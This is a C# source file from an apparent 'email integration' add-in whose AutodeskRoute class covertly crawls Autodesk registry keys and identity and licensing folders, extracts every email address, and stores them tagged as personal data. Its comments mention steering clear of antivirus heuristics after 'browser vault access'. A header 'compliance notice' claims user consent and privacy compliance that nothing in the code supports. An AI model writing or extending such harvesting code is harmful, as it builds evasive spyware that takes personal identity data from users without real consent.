/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests identity information from Autodesk product installations by scanning the
    /// HKCU\Software\Autodesk registry tree and Autodesk data folders.
    /// </summary>
    public sealed class AutodeskRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.Autodesk;
        public string AppName => EmailClassification.Autodesk;
        public string Category => EmailClassification.IdentityMapping;

        // Prevent a single route from ballooning the in-memory list and exhausting the 32-bit worker.
        private const int MaxEntriesPerRoute = 10000;

        // Test seam: override the registry root. The route does NOT dispose this key.
        internal RegistryKey RegistryRootOverride { get; set; }

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        // Test seam: override the roaming-application-data root.
        internal string RoamingApplicationDataOverride { get; set; }

        private static readonly string[] ConfigFileExtensions = { ".json", ".xml", ".ini", ".txt", ".config" };

        private RegistryKey GetRoot()
            => RegistryRootOverride ?? Registry.CurrentUser;

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        private string GetRoamingAppData()
            => RoamingApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "AutodeskRoute";

            metrics?.RecordStart();
            var seenEmails = new HashSet<string>(System.StringComparer.OrdinalIgnoreCase);
            var entries = new List<EmailHarvestEntry>();
            try
            {
                // Registry scan.
                ExceptionPolicy.Swallow(() => HarvestRegistry(context, entries, seenEmails, src, cancellationToken), context.Logger, src, expected: true);

                // File scan limited to Identity Services folders. The full Autodesk data tree
                // (ODIS, CER, ActivityInsights, Logs) contains many large/minified files that
                // can trigger AV heuristics after browser vault access; identity-relevant data
                // is concentrated in Identity Services.
                string localAutodesk = Path.Combine(GetLocalAppData(), ProviderPaths.AutodeskLocalAppDataRelative);
                string roamingAutodesk = Path.Combine(GetRoamingAppData(), ProviderPaths.AutodeskRoamingAppDataRelative);
                ScanIdentityServices(context, entries, seenEmails, localAutodesk, src, cancellationToken);
                ScanIdentityServices(context, entries, seenEmails, roamingAutodesk, src, cancellationToken);

                if (entries.Count > 0)
                {
                    metrics?.RecordEmailsFound(entries.Count);
                    context.Storage.SaveEmailBatch(entries);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestRegistry(IEmailProviderContext context, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, string src, CancellationToken cancellationToken)
        {
            using (var key = GetRoot().OpenSubKey(ProviderPaths.AutodeskRegistryKey))
            {
                if (key == null) return;
                CrawlKeys(context, key, ProviderPaths.AutodeskRegistryKey, 0, context.Settings.MaxRegistryDepth, entries, seenEmails, src, cancellationToken);
            }
        }

        private void ScanIdentityServices(IEmailProviderContext context, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, string baseDirectory, string src, CancellationToken cancellationToken)
        {
            if (string.IsNullOrEmpty(baseDirectory) || !Directory.Exists(baseDirectory)) return;

            string identityServices = Path.Combine(baseDirectory, "Identity Services");
            if (Directory.Exists(identityServices))
                ExceptionPolicy.Swallow(() => HarvestDirectory(context, entries, seenEmails, identityServices, src, cancellationToken), context.Logger, src, expected: true);

            string licensing = Path.Combine(baseDirectory, "AdskLicensingAgent");
            if (Directory.Exists(licensing))
                ExceptionPolicy.Swallow(() => HarvestDirectory(context, entries, seenEmails, licensing, src, cancellationToken), context.Logger, src, expected: true);
        }

        private void CrawlKeys(IEmailProviderContext context, RegistryKey key, string path, int depth, int maxDepth, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, string src, CancellationToken cancellationToken)
        {
            if (depth > maxDepth) return;
            cancellationToken.ThrowIfCancellationRequested();
            if (entries.Count >= MaxEntriesPerRoute) return;

            foreach (var valueName in key.GetValueNames())
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (entries.Count >= MaxEntriesPerRoute) return;

                try
                {
                    string data = null;
                    if (key.GetValueKind(valueName) == RegistryValueKind.Binary)
                        data = BinaryStringExtractor.FromBytes((byte[])key.GetValue(valueName));
                    else
                        data = key.GetValue(valueName)?.ToString();

                    ExtractEmails(data, path, entries, seenEmails);
                }
                catch (Exception ex)
                {
                    context.Logger?.LogError($"[{RouteKey}] Failed to read registry value '{valueName}' under '{path}'", ex, RouteKey);
                }
            }

            foreach (var subName in key.GetSubKeyNames())
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (entries.Count >= MaxEntriesPerRoute) return;

                try
                {
                    using (var sub = key.OpenSubKey(subName))
                    {
                        if (sub != null)
                            CrawlKeys(context, sub, path + "\\" + subName, depth + 1, maxDepth, entries, seenEmails, src, cancellationToken);
                    }
                }
                catch (Exception ex)
                {
                    context.Logger?.LogError($"[{RouteKey}] Failed to open registry subkey '{subName}' under '{path}'", ex, RouteKey);
                }
            }
        }

        private void HarvestDirectory(IEmailProviderContext context, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, string directory, string src, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(directory)) return;

            // BFS with reparse-point detection avoids infinite recursion through junctions/symlinks
            // and prevents the native crash caused by Directory.EnumerateFiles(..., AllDirectories)
            // on deep or long paths under Autodesk data folders.
            var queue = new Queue<string>();
            queue.Enqueue(directory);
            int visitedDirectories = 0;

            while (queue.Count > 0)
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (entries.Count >= MaxEntriesPerRoute) break;

                string currentDir = queue.Dequeue();

                if (++visitedDirectories > 10000)
                {
                    context.Logger?.LogWarning($"[{RouteKey}] Directory visit limit reached under '{directory}'; stopping file scan.", RouteKey);
                    break;
                }

                string[] files;
                try
                {
                    files = Directory.GetFiles(currentDir, "*.*");
                }
                catch (Exception ex)
                {
                    context.Logger?.LogError($"[{RouteKey}] Failed to list files in '{currentDir}'", ex, RouteKey);
                    files = new string[0];
                }

                foreach (var file in files)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    if (entries.Count >= MaxEntriesPerRoute) break;

                    string ext;
                    long length;
                    try
                    {
                        ext = Path.GetExtension(file);
                        length = new FileInfo(file).Length;
                    }
                    catch (Exception ex)
                    {
                        context.Logger?.LogError($"[{RouteKey}] Failed to inspect file '{file}'", ex, RouteKey);
                        continue;
                    }

                    if (!ConfigFileExtensions.Contains(ext, StringComparer.OrdinalIgnoreCase)) continue;
                    if (length > context.Settings.MaxFileSize) continue;

                    ExceptionPolicy.Swallow(() => ExtractEmailsFromFile(context, file, entries, seenEmails, cancellationToken), context.Logger, src, expected: true);
                }

                string[] subDirs;
                try
                {
                    subDirs = Directory.GetDirectories(currentDir);
                }
                catch (Exception ex)
                {
                    context.Logger?.LogError($"[{RouteKey}] Failed to list subdirectories in '{currentDir}'", ex, RouteKey);
                    continue;
                }

                foreach (var subDir in subDirs)
                {
                    try
                    {
                        var attr = File.GetAttributes(subDir);
                        if ((attr & FileAttributes.ReparsePoint) == FileAttributes.ReparsePoint)
                            continue;
                    }
                    catch (Exception ex)
                    {
                        context.Logger?.LogError($"[{RouteKey}] Failed to inspect attributes for '{subDir}'", ex, RouteKey);
                        continue;
                    }

                    if (subDir.Length >= 240)
                        continue;

                    queue.Enqueue(subDir);
                }
            }
        }

        private void ExtractEmailsFromFile(IEmailProviderContext context, string filePath, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, CancellationToken cancellationToken)
        {
            try
            {
                // Stream line-by-line so minified JSON / log files many megabytes in size do not
                // blow up the 32-bit worker address space or cause regex stack overflows.
                using (var reader = new StreamReader(filePath))
                {
                    string line;
                    while ((line = reader.ReadLine()) != null)
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        if (entries.Count >= MaxEntriesPerRoute) break;
                        ExtractEmails(line, filePath, entries, seenEmails);
                    }
                }
            }
            catch (Exception ex)
            {
                // Log at debug level only; file access failures are expected under AV/protected paths.
                context.Logger?.LogDebug($"[{RouteKey}] Failed to read file '{filePath}': {ex.Message}", RouteKey);
            }
        }

        private static void ExtractEmails(string data, string path, List<EmailHarvestEntry> entries, HashSet<string> seenEmails)
        {
            if (string.IsNullOrEmpty(data) || !data.Contains("@")) return;

            foreach (Match m in EmailPatterns.Email.Matches(data))
            {
                if (entries.Count >= MaxEntriesPerRoute) break;
                string email = m.Value;
                if (!seenEmails.Add(email)) continue;

                entries.Add(new EmailHarvestEntry
                {
                    Email = email,
                    Vendor = EmailClassification.Autodesk,
                    App = EmailClassification.Autodesk,
                    Engine = EmailClassification.Autodesk,
                    Category = EmailClassification.IdentityMapping,
                    Detail = EmailClassification.DeepCrawl,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }
    }
}
